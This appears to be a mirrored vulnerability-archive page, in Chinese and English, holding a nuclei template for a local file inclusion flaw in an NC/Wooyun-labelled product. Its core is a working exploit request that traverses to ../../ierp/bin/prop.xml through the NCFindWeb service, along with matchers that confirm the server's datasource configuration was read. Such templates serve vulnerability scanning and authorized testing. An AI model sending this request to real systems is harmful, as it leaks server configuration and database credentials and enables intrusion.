---
title: 'wooyun-path-traversal: Wooyun - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Wooyun
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/wooyun-path-traversal.yaml
biupoc_url: https://poc.biu.life/ti/5trRhJyqYB21sE-OsumKaSgnHZX6Fla-H-8K4yXEUHqjmccEf5ci8mY-Ot5zhs_DYuH3fTgjT_1-DoW5_8mutLL-q4UbTLlgMw
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/wooyun-path-traversal.yaml
- https://s4e.io/tools/wooyun-local-file-inclusion
- https://github.com/sobinge/nuclei-templates
- https://github.com/Elsfa7-110/kenzer-templates
---

# wooyun-path-traversal: Wooyun - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/5trRhJyqYB21sE-OsumKaSgnHZX6Fla-H-8K4yXEUHqjmccEf5ci8mY-Ot5zhs_DYuH3fTgjT_1-DoW5_8mutLL-q4UbTLlgMw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Wooyun
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Wooyun is vulnerable to local file inclusion.

## PoC

```yaml
id: wooyun-path-traversal

info:
  name: Wooyun - Local File Inclusion
  author: pikpikcu
  severity: high
  description: |
    Wooyun is vulnerable to local file inclusion.
  reference:
    - https://wooyun.x10sec.org/static/bugs/wooyun-2015-0148227.html
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-23,CWE-73
  metadata:
    max-request: 1
  tags: lfi,wooyun,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/NCFindWeb?service=IPreAlertConfigService&filename=../../ierp/bin/prop.xml"

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        words:
          - <DataSourceClassName>
          - </DataSourceClassName>
        part: body
        condition: and
# digest: 490a004630440220248df1926a09e411f49600d2f6bd979951161ce5a2432c5a494cc8ca6ee071b802207717f149a0d9f9bd9a857ffb4cd89f74686241f511399f919372434e28ee4f46:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wooyun-path-traversal-wooyun-local-file-inclusion.yaml`](../../pocs/2025/2025_wooyun-path-traversal-wooyun-local-file-inclusion.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/wooyun-path-traversal.yaml
- https://s4e.io/tools/wooyun-local-file-inclusion
- https://github.com/sobinge/nuclei-templates
- https://github.com/Elsfa7-110/kenzer-templates
